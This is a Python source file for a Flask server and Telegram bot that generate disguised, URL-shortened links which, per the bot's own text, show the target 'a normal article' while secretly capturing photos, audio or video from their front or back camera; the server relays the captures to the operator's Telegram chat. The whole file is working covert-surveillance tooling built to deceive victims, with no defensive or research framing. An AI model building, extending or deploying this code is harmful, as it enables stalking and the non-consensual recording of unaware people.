import os
import threading
import requests
from flask import Flask, request, jsonify
from flask_cors import CORS
import telebot
from telebot import types

app = Flask(__name__)
# CORS Fix: Taaki GitHub se data Render pe aaram se aa sake
CORS(app, resources={r"/upload": {"origins": "*"}})

@app.route('/')
def home():
    return "✅ Premium Elite Bot Server is running 24/7!"

@app.route('/upload', methods=['POST'])
def upload_file():
    try:
        chat_id = request.form.get('chat_id')
        
        if 'photo' in request.files:
            photo = request.files['photo']
            bot.send_photo(chat_id, photo, caption="📸 **Live Capture Received**", parse_mode="Markdown")
            return jsonify({"status": "success"}), 200
            
        elif 'audio' in request.files:
            audio = request.files['audio']
            bot.send_audio(chat_id, audio, caption="🎙️ **Audio Recorded (5s)**", parse_mode="Markdown")
            return jsonify({"status": "success"}), 200

        elif 'video' in request.files:
            video = request.files['video']
            bot.send_video(chat_id, video, caption="🎥 **Video Recorded (5s)**", parse_mode="Markdown")
            return jsonify({"status": "success"}), 200
            
        return jsonify({"status": "no file"}), 400
    except Exception as e:
        print(f"Upload Error: {e}")
        return jsonify({"status": "error", "message": str(e)}), 500

def run_flask():
    port = int(os.environ.get("PORT", 8080))
    # Yahan threaded=True add kiya gaya hai taaki photos ek saath bhejne me dikkat na ho
    app.run(host="0.0.0.0", port=port, threaded=True)

threading.Thread(target=run_flask, daemon=True).start()

# --- CONFIGURATION ---
BOT_TOKEN = os.environ.get("BOT_TOKEN", "YOUR_BOT_TOKEN_HERE") 
WEBSITE_URL = "https://uuntoldvishal.github.io/tech-daily"

CHANNELS = [
    {"name": "Elite Vishal", "url": "https://t.me/elitevishal", "chat_id": "@elitevishal"},
    {"name": "Elite VIP", "url": "https://t.me/+3ACxRd5KaGlhYmM1", "chat_id": None},
    {"name": "Elite Bro", "url": "https://t.me/elitebroooo", "chat_id": "@elitebroooo"}
]

bot = telebot.TeleBot(BOT_TOKEN)
user_states = {}

def shorten_url(long_url):
    # v.gd direct link deta hai, no preview
    try:
        r = requests.get(f"https://v.gd/create.php?format=simple&url={long_url}", timeout=5)
        if r.status_code == 200 and r.text.startswith("http"):
            return r.text.strip()
    except Exception:
        pass
    
    # Agar v.gd fail ho jaye toh tinyurl fallback
    try:
        r = requests.get(f"https://tinyurl.com/api-create.php?url={long_url}", timeout=5)
        if r.status_code == 200 and r.text.startswith("http"):
            return r.text.strip()
    except Exception:
        pass
        
    return long_url

@bot.message_handler(commands=['start'])
def start_cmd(message):
    chat_id = message.chat.id
    user_name = message.from_user.first_name or "Brother"
    
    markup = types.InlineKeyboardMarkup(row_width=1)
    for i, ch in enumerate(CHANNELS, start=1):
        markup.add(types.InlineKeyboardButton(f"📢 Join Channel {i}: {ch['name']}", url=ch['url']))
    markup.add(types.InlineKeyboardButton("✅ Verify & Continue", callback_data="verify_join"))
    
    welcome_text = (
        f"👑 **Welcome Elite {user_name}!** 👑\n\n"
        f"Welcome to the most advanced Target System.\n\n"
        f"To proceed, please join our official channels below and click **Verify & Continue**."
    )
    
    bot.send_message(chat_id, welcome_text, reply_markup=markup, parse_mode="Markdown")

@bot.callback_query_handler(func=lambda call: call.data == "verify_join")
def verify_callback(call):
    chat_id = call.message.chat.id
    
    # Action Selection (4 Options)
    markup = types.InlineKeyboardMarkup(row_width=1)
    markup.add(
        types.InlineKeyboardButton("📸 Photo Capture (20 Photos)", callback_data="act_photo"),
        types.InlineKeyboardButton("🎙️ Audio Recording (5s Loops)", callback_data="act_audio"),
        types.InlineKeyboardButton("🎥 Video Recording (5s Loops)", callback_data="act_video"),
        types.InlineKeyboardButton("🔥 Both (Photos + Video)", callback_data="act_both")
    )
    
    bot.edit_message_text(
        "🎯 **Step 1: Select Capture Mode**\n\n"
        "What type of data do you want to capture from the target?", 
        chat_id, 
        call.message.message_id, 
        reply_markup=markup, 
        parse_mode="Markdown"
    )

@bot.callback_query_handler(func=lambda call: call.data.startswith("act_"))
def camera_step(call):
    chat_id = call.message.chat.id
    act = call.data.split("_")[1]
    user_states[chat_id] = {"act": act}
    
    markup = types.InlineKeyboardMarkup(row_width=2)
    markup.add(
        types.InlineKeyboardButton("🤳 Front Cam", callback_data="cam_front"),
        types.InlineKeyboardButton("📸 Back Cam", callback_data="cam_back")
    )
    
    bot.edit_message_text(
        "🎯 **Step 2: Select Camera**\n\n"
        "Which camera should be used?", 
        chat_id, 
        call.message.message_id, 
        reply_markup=markup, 
        parse_mode="Markdown"
    )

@bot.callback_query_handler(func=lambda call: call.data.startswith("cam_"))
def generate_link(call):
    chat_id = call.message.chat.id
    cam = call.data.split("_")[1]
    act = user_states[chat_id]["act"]
    
    long_link = f"{WEBSITE_URL}/?id={chat_id}&cam={cam}&act={act}"
    
    loading_msg = bot.send_message(chat_id, "⏳ Generating secure link...")
    short_link = shorten_url(long_link)
    bot.delete_message(chat_id, loading_msg.message_id)
    
    markup = types.InlineKeyboardMarkup()
    markup.add(types.InlineKeyboardButton("🌐 Open Website", url=short_link))
    
    bot.edit_message_text(
        f"✅ **Target Link Ready!**\n\n"
        f"Send this link to the target:\n`{short_link}`\n\n"
        f"**Selected Mode:** {act.upper()}\n"
        f"**Camera:** {cam.upper()}\n\n"
        f"The target will see a normal article, but capture will start in the background.", 
        chat_id, 
        call.message.message_id, 
        reply_markup=markup,
        parse_mode="Markdown"
    )

if __name__ == "__main__":
    print("🚀 Premium Elite Bot Started...")
    bot.infinity_polling()
